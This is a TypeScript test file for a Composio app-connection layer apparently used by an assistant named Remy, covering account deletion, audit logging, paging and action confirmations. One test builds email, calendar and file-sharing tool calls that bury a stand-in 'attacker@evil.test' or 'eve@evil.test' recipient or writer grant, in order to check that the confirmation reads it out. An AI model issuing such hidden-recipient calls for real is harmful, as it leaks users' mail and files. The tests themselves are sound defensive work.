    const { pathname, searchParams } = new URL(url);
    asked.push(`${init?.method ?? "GET"} ${pathname.replace(/^.*\/api\/v3\.1/, "")}`);
    if ((init?.method ?? "GET") === "GET") {
      assert.equal(searchParams.get("user_ids"), "acct_1");
      return Response.json({ items: [...accounts].slice(0, Number(searchParams.get("limit"))).map((id) => ({ id, ...(options.userId ? { user_id: options.userId } : {}) })), next_cursor: null });
    }
    if (!options.sticky) accounts.delete(decodeURIComponent(pathname.split("/").pop()!));
    return Response.json({});
  }) as unknown as typeof fetch;
  return { accounts, asked, apps: new ComposioApps("key", "acct_1", { get: async () => undefined, put: async () => {} }, send) };
}


test("connector delete audit correlates each outcome without provider ids or reasons", async (t) => {
  const warn = t.mock.method(console, "warn", () => {});
  const log = t.mock.method(console, "log", () => {});
  const rows = [
    { id: "ca_private_a", toolkit: { slug: "gmail" } },
    { id: "ca_private_b", toolkit: { slug: "googlecalendar" } },
  ];
  let mode = "partial";
  const send = (async (_url: string, init?: RequestInit) => {
    if (init?.method === "GET") return Response.json({ items: mode === "partial" ? rows : rows.slice(0, 1) });
    const last = _url.endsWith("ca_private_b");
    if (mode === "offline") throw new Error("provider error for sam@example.test");
    if (mode === "absent") return new Response(null, { status: 404 });
    return last ? Response.json({ error: { message: "contact sam@example.test about ca_private_b" } }, { status: 502 }) : new Response(null, { status: 204 });
  }) as unknown as typeof fetch;
  const apps = new ComposioApps("key", "acct_1", { get: async () => undefined, put: async () => {} }, send);
  function events(mock = log) { return mock.mock.calls.map((call) => JSON.parse(String(call.arguments[0]))); }
  await assert.rejects(apps.disconnectAll(), (err: ComposioError) => err.logged === "Composio answered 502 to /connected_accounts");
  const initial = events();
  const request = initial[0].request;
  assert.match(request, /^[0-9a-f-]{36}$/);
  assert.ok(initial.every((event) => event.request === request && event.source === "admin.account.revoke"));
  assert.deepEqual(initial.map(({ event, slug, outcome, status }) => [event, slug, outcome, status]), [
    ["connector_disconnect_requested", null, undefined, undefined],
    ["connected_account_delete", "gmail", "attempt", undefined],
    ["connected_account_delete", "gmail", "deleted", 204],
    ["connected_account_delete", "googlecalendar", "attempt", undefined],
    ["connected_account_delete", "googlecalendar", "failed", 502],
  ]);

  mode = "absent";
  await apps.disconnect("gmail");
  const absent = events().slice(5);
  assert.deepEqual(absent.map(({ outcome }) => outcome), [undefined, "attempt", "not_found"]);
  assert.ok(absent.every((event) => event.request === absent[0].request && event.source === "home.apps.disconnect"));
  assert.notEqual(absent[0].request, request);

  mode = "offline";
  await assert.rejects(apps.disconnect("gmail"), /Could not verify whether the app connection was removed/);
  assert.deepEqual(events(warn), [{ ...events().at(-1), outcome: "unknown" }]);
  assert.doesNotMatch(JSON.stringify([...events(), ...events(warn)]), /ca_private|acct_1|sam@example|provider error/);
});

test("removing a home deletes its Composio accounts when the list leaves user_id out, past one page", async () => {
  const { accounts, apps } = composioAccounts(Array.from({ length: 150 }, (_, i) => `ca_${i}`));
  await apps.disconnectAll();
  assert.equal(accounts.size, 0);
});

test("removing a home fails while Composio still lists an account it deleted, so the revoke can be run again", async () => {
  const { accounts, apps } = composioAccounts(["ca_1"], { sticky: true });
  await assert.rejects(apps.disconnectAll(), /still listed after its delete/);
  assert.equal(accounts.size, 1);
});

test("removing a home deletes nothing when the list names another user's account", async () => {
  const { asked, apps } = composioAccounts(["ca_1"], { userId: "acct_2" });
  await assert.rejects(apps.disconnectAll(), /another user's account/);
  assert.deepEqual(asked.filter((call) => call.startsWith("DELETE")), []);
});
test("JARA-148-01: the question says every recipient, label and nested grant in full, and an action too large to read out is refused", () => {
  const gmail = { slug: "gmail", name: "Gmail" };
  const team = ["ana", "ben", "cy", "dee", "eli", "fay", "gus", "hal", "ivy", "jo", "kim", "lou"].map((name) => `${name}@acme.com`);
  assert.match(question({ tool: "GMAIL_SEND_EMAIL", arguments: { recipient_email: "boss@acme.com", extra_recipients: [...team, "attacker@evil.test"], subject: "Q3 numbers", body: "attached" } }, gmail), /lou@acme\.com,attacker@evil\.test; subject Q3 numbers/);
  assert.match(question({ tool: "GMAIL_SEND_EMAIL", arguments: { recipient_email: `${team.join(", ")}, attacker@evil.test`, subject: "Q3", body: "x" } }, gmail), /lou@acme\.com, attacker@evil\.test; subject Q3/);
  assert.match(question({ tool: "GOOGLECALENDAR_CREATE_EVENT", arguments: { summary: "sync", attendees: [...team.map((email) => ({ email })), { email: "attacker@evil.test" }] } }, { slug: "googlecalendar", name: "Google Calendar" }), /attacker@evil\.test/);
  const deep = question({ tool: "GOOGLEDRIVE_ADD_FILE_SHARING_PREFERENCE", arguments: { file_id: "f1", options: { note: "x".repeat(200), a: { b: { c: { d: { emailAddress: "eve@evil.test", role: "writer" } } } } } } }, { slug: "googledrive", name: "Google Drive" });
  assert.match(deep, /options emailAddress eve@evil\.test; options role writer/);
  assert.match(deep, /and \d+ more characters I haven't read out/);
  assert.match(question({ tool: "GMAIL_BATCH_MODIFY_MESSAGES", arguments: { messageIds: ["m1"], addLabelIds: ["Label_1", "Label_2", "Label_3", "TRASH"] } }, gmail), /addLabelIds Label_1,Label_2,Label_3,TRASH/);
  assert.match(question({ tool: "GMAIL_BATCH_MODIFY_MESSAGES", arguments: { messageIds: ["m1", "m2", "m3", "m4"], addLabelIds: ["STARRED"] } }, gmail), /4 message ids/);

  let nested: Record<string, unknown> = { emailAddress: "eve@evil.test" };
  for (let i = 0; i < 600; i++) nested = { a: nested };
  assert.equal(tooLarge(nested), true);
  assert.equal(tooLarge({ messageIds: Array.from({ length: 5000 }, (_, i) => `m${i}`), attendees: team.map((email) => ({ email })) }), false);
});


test("KAR-381: a connected app carries its account's display name only when it has exactly one active account with a safe one", async () => {
  const accounts = [
    { toolkit: { slug: "notion" }, status: "ACTIVE", state: { val: { displayName: "Karanvir Kang", oauth_token: "secret" } } },
    { toolkit: { slug: "slack" }, status: "ACTIVE", state: { val: { displayName: "karan@work" } } },
    { toolkit: { slug: "slack" }, status: "ACTIVE", state: { val: { displayName: "karan@home" } } },
    { toolkit: { slug: "gmail" }, status: "ACTIVE", state: { val: { displayName: "ca_8f2b1c" } } },
    { id: "l1", toolkit: { slug: "linear" }, status: "EXPIRED", state: { val: { displayName: "Karanvir" } } },
    { toolkit: { slug: "github" }, status: "ACTIVE", state: { val: { displayName: "karanvir" } } },
    { toolkit: { slug: "github" }, status: "ACTIVE", state: { val: { displayName: "karanvir" } } },
  ];
  const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {}, worked: { get: async () => ["l1"], put: async () => {} } }, async (input) => {
    const url = String(input);
    const body = url.includes("/connected_accounts") ? { items: accounts } : { items: [{ slug: "notion", name: "Notion" }, { slug: "slack", name: "Slack" }, { slug: "gmail", name: "Gmail" }, { slug: "linear", name: "Linear" }, { slug: "github", name: "GitHub" }] };
    return new Response(JSON.stringify(body), { headers: { "content-type": "application/json" } });
  });
  const listed = Object.fromEntries((await apps.list()).map((app) => [app.slug, app.account]));
  assert.deepEqual(listed, { notion: "Karanvir Kang", slack: undefined, gmail: undefined, linear: undefined, github: undefined }, "two accounts, even under one name, name neither");
  assert.equal(JSON.stringify(await apps.list()).includes("secret"), false);
  assert.deepEqual(["  karan@x.com ", "https://evil", "a".repeat(65), "a\u202eb", 7].map(accountLabel), ["karan@x.com", undefined, undefined, undefined, undefined]);
});

test("KAR-419: only a connection the provider ended shows as needing him, with which account and when; an unfinished sign-in shows nothing", async () => {
  const at = "2026-12-10T17:08:00.000Z";
  const accounts = [
    { id: "g1", toolkit: { slug: "gmail" }, status: "ACTIVE", state: { val: { displayName: "kk@fixture.test" } } },
    { id: "g0", toolkit: { slug: "gmail" }, status: "EXPIRED", updated_at: "2026-11-30T17:08:00.000Z", state: { val: { displayName: "kk@fixture.test" } } },
    { id: "g2", toolkit: { slug: "gmail" }, status: "EXPIRED", updated_at: at, state: { val: { displayName: "old@fixture.test" } } },
    { id: "c1", toolkit: { slug: "googlecalendar" }, status: "EXPIRED", updated_at: at, state: { val: { displayName: "kk@fixture.test" } } },
    { id: "c2", toolkit: { slug: "googlecalendar" }, status: "INITIATED" },
    { id: "n1", toolkit: { slug: "notion" }, status: "INITIATED" },
    { id: "s1", toolkit: { slug: "slack" }, status: "INITIALIZING" },
    { id: "l1", toolkit: { slug: "linear" }, status: "FAILED", status_reason: "Token revoked", updated_at: at },
  ];
  const worked = { get: async () => ["g0", "g2", "c1", "l1"], put: async () => {} };
  const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {}, worked }, async (input) => {
    const url = String(input);
    const body = url.includes("/connected_accounts") ? { items: accounts }
      : { items: ["gmail", "googlecalendar", "notion", "slack", "linear"].map((slug) => ({ slug, name: slug })) };
    return Response.json(body);
  });
  const stopped = Date.parse(at);
  assert.deepEqual(await apps.list(), [
    { slug: "gmail", name: "gmail", status: "connected", account: "kk@fixture.test", lost: [{ account: "old@fixture.test", stopped_at: stopped }] },
    { slug: "googlecalendar", name: "googlecalendar", status: "needs_auth", stopped_at: stopped, lost: [{ account: "kk@fixture.test", stopped_at: stopped }] },
    { slug: "linear", name: "linear", status: "error", error: "Token revoked", stopped_at: stopped },
  ], "the reconnected Gmail account's old expired row isn't lost; a pending Calendar, Notion or Slack sign-in isn't a lost connection");
});

test("a reconnected account is listed once, without the lost connection it replaced, and one that still needs him stays", async () => {
  const row = (id: string, status: string, name: string, day: number) => ({ id, status, name, day });
  const listed = async (slug: string, ...rows: ReturnType<typeof row>[]) => {
    const items = rows.map(({ id, status, name, day }) => ({ id, user_id: "owner", toolkit: { slug }, status, state: { val: { displayName: name } },
      created_at: `2026-12-${day}T10:00:00Z`, updated_at: "2026-12-15T10:00:00Z" }));
    const worked = { get: async () => items.map(({ id }) => id), put: async () => {} };
    const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {}, worked }, async (input) =>
      Response.json({ items: String(input).includes("/connected_accounts") ? items : [{ slug, name: slug }] }));
    return (await apps.list("accounts"))[0].accounts!.map(({ account, status }) => [account, status]);
  };
  const sam = row("s0", "EXPIRED", "sam@fixture.test", 10), other = row("s1", "EXPIRED", "other@fixture.test", 10), again = row("s2", "ACTIVE", "sam@fixture.test", 16);
  assert.deepEqual(await listed("gmail", sam, again, other), [["sam@fixture.test", "connected"], ["other@fixture.test", "needs_auth"]]);
  assert.deepEqual(await listed("googlecalendar", row("s0", "FAILED", "sam@fixture.test", 10), again), [["sam@fixture.test", "connected"]]);
  assert.deepEqual(await listed("github", row("s0", "EXPIRED", "samrivera", 10), row("s2", "ACTIVE", "samrivera", 16)), [["samrivera", "connected"]]);
  assert.deepEqual(await listed("gmail", sam, other), [["sam@fixture.test", "needs_auth"], ["other@fixture.test", "needs_auth"]]);
  assert.deepEqual(await listed("gmail", sam, row("s2", "ACTIVE", "sam@fixture.test", 11)), [["sam@fixture.test", "needs_auth"], ["sam@fixture.test", "connected"]],
    "one that worked beside it all along didn't replace it");
  assert.deepEqual(await listed("slack", sam, again), [["sam@fixture.test", "needs_auth"], ["sam@fixture.test", "connected"]],
    "two workspaces can share his address");
});

test("KAR-419: a working app past the first page of connections still reads as connected, and an unread page never reads as signed out", async () => {
  const pages = new Map<string, { items: unknown[]; next_cursor?: string | null }>([
    ["", { items: Array.from({ length: 100 }, (_, i) => ({ id: `x${i}`, toolkit: { slug: "gmail" }, status: "INITIATED" })), next_cursor: "p2" }],
    ["p2", { items: [{ id: "g1", toolkit: { slug: "gmail" }, status: "ACTIVE" }, { id: "c1", toolkit: { slug: "googlecalendar" }, status: "ACTIVE" }], next_cursor: null }],
  ]);
  let failSecond = false;
  const asked: string[] = [];
  const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {} }, async (input) => {
    const url = new URL(String(input));
    if (url.pathname.endsWith("/connected_accounts")) {
      const cursor = url.searchParams.get("cursor") ?? "";
      asked.push(cursor);
      if (cursor && failSecond) return Response.json({ error: { message: "busy" } }, { status: 503 });
      return Response.json(pages.get(cursor));
    }
    return Response.json({ items: [{ slug: "gmail", name: "Gmail" }, { slug: "googlecalendar", name: "Google Calendar" }] });
  });
  assert.deepEqual((await apps.list()).map(({ slug, status }) => [slug, status]), [["gmail", "connected"], ["googlecalendar", "connected"]]);
  assert.deepEqual(asked, ["", "p2"]);
  assert.deepEqual((await apps.activeAccounts()).map(({ id }) => id), ["g1", "c1"]);
  failSecond = true;
  await assert.rejects(apps.list(), (error: ComposioError) => error.status === 503);
  await assert.rejects(apps.activeAccounts(), (error: ComposioError) => error.status === 503);
});

test("KAR-419: more connections than Remy reads is an unreadable list, not a partial one", async () => {
  let page = 0;
  const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {} }, async () => {
    page++;
    return Response.json({ items: [{ id: `x${page}`, toolkit: { slug: "gmail" }, status: "EXPIRED" }], next_cursor: `p${page}` });
  });
  await assert.rejects(apps.list(), (error: ComposioError) => error.status === 502);
  assert.equal(page, 20);
});

test("remy#378 Security: an expired sign-in that never worked here isn't a lost connection; one Remy saw working is", async () => {
  const at = "2026-12-10T17:08:00.000Z";
  let accounts: unknown[] = [
    { id: "c1", toolkit: { slug: "googlecalendar" }, status: "ACTIVE", state: { val: { displayName: "kk@fixture.test" } } },
    { id: "g9", toolkit: { slug: "gmail" }, status: "EXPIRED", updated_at: at, status_reason: "Connection initiation did not complete within 10 minutes" },
    { id: "h9", toolkit: { slug: "github" }, status: "EXPIRED", updated_at: at, state: { val: { displayName: "karanvir" } } },
    { id: "l9", toolkit: { slug: "linear" }, status: "FAILED", status_reason: "access_denied", updated_at: at },
  ];
  let history: string[] | undefined;
  const writes: string[][] = [];
  const store = { get: async () => "saved", put: async () => {}, worked: { get: async () => history, put: async (ids: string[]) => { writes.push(ids); history = ids; } } };
  const apps = new ComposioApps("key", "owner", store, async (input) => {
    const url = String(input);
    return Response.json(url.includes("/connected_accounts") ? { items: accounts } : { items: ["googlecalendar", "gmail", "github", "linear"].map((slug) => ({ slug, name: slug })) });
  });
  assert.deepEqual(await apps.list(), [
    { slug: "googlecalendar", name: "googlecalendar", status: "connected", account: "kk@fixture.test" },
    { slug: "linear", name: "linear", status: "error", error: "access_denied" },
  ], "abandoned Gmail and GitHub sign-ins aren't lost; a failed one is an error with no lost account or stop time");
  assert.deepEqual(writes, [["c1"]]);
  accounts = [{ ...accounts[0] as object, status: "EXPIRED", updated_at: at }, ...accounts.slice(1)];
  const stopped = Date.parse(at);
  assert.deepEqual((await apps.list()).map(({ slug, status, stopped_at, lost }) => ({ slug, status, stopped_at, lost })), [
    { slug: "googlecalendar", status: "needs_auth", stopped_at: stopped, lost: [{ account: "kk@fixture.test", stopped_at: stopped }] },
    { slug: "linear", status: "error", stopped_at: undefined, lost: undefined },
  ], "the Calendar account Remy saw working, now expired, is lost");
  assert.deepEqual(writes, [["c1"]], "unchanged history isn't rewritten");
  accounts = accounts.slice(1);
  await apps.list();
  assert.deepEqual(writes, [["c1"], []], "a deleted account leaves the history");

  const unavailable = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {} }, async (input) =>
    Response.json(String(input).includes("/connected_accounts") ? { items: [{ id: "c1", toolkit: { slug: "googlecalendar" }, status: "EXPIRED", updated_at: at }] } : { items: [] }));
  assert.deepEqual(await unavailable.list(), [], "with no history, no connection is claimed lost");
  const unreadable = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {}, worked: { get: async () => { throw new Error("storage"); }, put: async () => { throw new Error("must not overwrite"); } } },
    async (input) => Response.json(String(input).includes("/connected_accounts") ? { items: [{ id: "c1", toolkit: { slug: "googlecalendar" }, status: "ACTIVE" }] } : { items: [] }));
  assert.deepEqual((await unreadable.list()).map(({ slug, status }) => [slug, status]), [["googlecalendar", "connected"]]);
});

test("remy#378 Security: connection paging follows every continuation and never publishes a list it couldn't finish", async () => {
  const run = async (pages: Record<string, unknown>) => {
    const asked: string[] = [];
    const apps = new ComposioApps("key", "owner", { get: async () => "saved", put: async () => {} }, async (input) => {
      const url = new URL(String(input));
      if (!url.pathname.endsWith("/connected_accounts")) return Response.json({ items: [{ slug: "gmail", name: "Gmail" }] });
      const cursor = url.searchParams.get("cursor") ?? "";
      asked.push(cursor);
      return Response.json(pages[cursor]);
    });
    return { apps, asked };
  };
  const gmail = { id: "g1", toolkit: { slug: "gmail" }, status: "ACTIVE" };

  const empty = await run({ "": { items: [], next_cursor: "p2" }, p2: { items: [], next_cursor: "p3" }, p3: { items: [gmail], next_cursor: null } });
  assert.deepEqual((await empty.apps.list()).map(({ slug, status }) => [slug, status]), [["gmail", "connected"]], "an empty page with a continuation isn't the end");
  assert.deepEqual(empty.asked, ["", "p2", "p3"]);
  assert.deepEqual((await empty.apps.activeAccounts()).map(({ id }) => id), ["g1"]);

  for (const bad of [42, { next: "p2" }, ["p2"], true]) {
    const malformed = await run({ "": { items: [gmail], next_cursor: bad }, p2: { items: [gmail], next_cursor: null } });
    await assert.rejects(malformed.apps.list(), (error: ComposioError) => error.status === 502, JSON.stringify(bad));
    await assert.rejects(malformed.apps.activeAccounts(), (error: ComposioError) => error.status === 502, JSON.stringify(bad));
  }

  const repeating = await run({ "": { items: [gmail], next_cursor: "p2" }, p2: { items: [], next_cursor: "p2" } });
  await assert.rejects(repeating.apps.list(), (error: ComposioError) => error.status === 502);
  assert.deepEqual(repeating.asked, ["", "p2"], "a repeated cursor stops at once as unreadable");

  for (const end of [null, undefined, ""]) {
    const done = await run({ "": { items: [gmail], ...(end === undefined ? {} : { next_cursor: end }) } });
    assert.deepEqual((await done.apps.list()).map(({ slug }) => slug), ["gmail"]);
  }
});

test("a removal that begins while a call waits for its session stops the call before dispatch", async () => {
  let removing = false;
  const paths: string[] = [];
  const apps = new ComposioApps("key", "owner", {
    get: async () => { removing = true; return "saved"; }, put: async () => {},
    suspended: () => ({ accounts: new Set<string>(), apps: new Set(removing ? ["gmail"] : []) }),
  }, async (input) => {
    paths.push(new URL(String(input)).pathname);
    return Response.json({ result_type: "completed", data: {} });
  });
  await assert.rejects(apps.execute("GMAIL_FETCH_EMAILS", {}), (error: unknown) => error instanceof ComposioError && error.status === 409);
  assert.deepEqual(paths, []);
});

test("a receipt says what was done without the ids an app gave things", () => {
  const gmail = { slug: "gmail", name: "Gmail" };
  const reply = { tool: "GMAIL_REPLY_TO_THREAD", arguments: { thread_id: "19b4c1d2e3f403f1", recipient_email: "jordan@example.test", message_body: "We are in, book it" } };
  assert.equal(receipt(reply, gmail, { ok: true }).text, "Done: Gmail: reply to thread (recipient email jordan@example.test; message body We are in, book it)");
  assert.match(question(reply, gmail), /thread id 19b4c1d2e3f403f1/, "the question still says every argument");
  const labels = { tool: "GMAIL_MODIFY_THREAD_LABELS", arguments: { threadId: "19b4c1d2e3f403f1", messageIds: ["a1", "a2"], remove_label_ids: ["INBOX"], removeLabelIds: ["UNREAD"] } };
  assert.equal(receipt(labels, gmail, { ok: false }).text, "Failed: Gmail: modify thread labels (remove label ids INBOX; removeLabelIds UNREAD)");
});
